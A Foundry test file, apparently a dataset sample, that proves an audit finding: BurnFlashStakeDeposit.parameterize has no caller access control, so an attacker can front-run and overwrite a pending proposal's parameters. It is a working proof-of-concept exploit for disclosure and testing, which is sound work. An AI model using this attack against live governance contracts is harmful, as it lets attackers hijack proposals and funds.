// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-01-behodler__M13
// Bug: BurnFlashStakeDeposit.parameterize(...) is only protected by notCurrent, with no caller access control.
// Test: After a proposer parameterizes the proposal, an unauthorized attacker calls parameterize(...) before it becomes current and overwrites all proposal parameters.
pragma solidity ^0.8.4;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2022-01-behodler/M13_FlashGovernanceArbiter/BurnFlashStakeDeposit.sol";

contract MockLimboDAO {
    address public currentProposal;

    function currentProposalState() external view returns (uint256, uint256, address, uint256, address) {
        return (0, 0, address(0), 0, currentProposal);
    }
}

contract BurnFlashStakeDepositPoCTest is Test {
    BurnFlashStakeDeposit proposal;
    MockLimboDAO dao;

    address proposer = address(0xA11CE);
    address attacker = address(0xBAD);
    address legitUser = address(0x1111);
    address legitAsset = address(0x2222);
    address legitGoverner = address(0x3333);
    address legitTarget = address(0x4444);

    function setUp() public {
        dao = new MockLimboDAO();
        proposal = new BurnFlashStakeDeposit(address(dao), "Burn flash stake");

        vm.prank(proposer);
        proposal.parameterize(legitUser, legitAsset, 100e18, legitGoverner, legitTarget);
    }

    function test_parameterize_overwritesProposalParamsByUnauthorizedCaller() public {
        (address userBefore, address assetBefore, uint256 amountBefore, address govBefore, address targetBefore) = proposal.params();
        assertEq(userBefore, legitUser);
        assertEq(assetBefore, legitAsset);
        assertEq(amountBefore, 100e18);
        assertEq(govBefore, legitGoverner);
        assertEq(targetBefore, legitTarget);

        // Unauthorized attacker front-runs lodgeProposal and overwrites parameters
        vm.prank(attacker);
        proposal.parameterize(attacker, address(0xDEAD), 1, address(0xBEEF), address(0xCAFE));

        (address userAfter, address assetAfter, uint256 amountAfter, address govAfter, address targetAfter) = proposal.params();
        assertEq(userAfter, attacker);
        assertEq(assetAfter, address(0xDEAD));
        assertEq(amountAfter, 1);
        assertEq(govAfter, address(0xBEEF));
        assertEq(targetAfter, address(0xCAFE));
    }
}
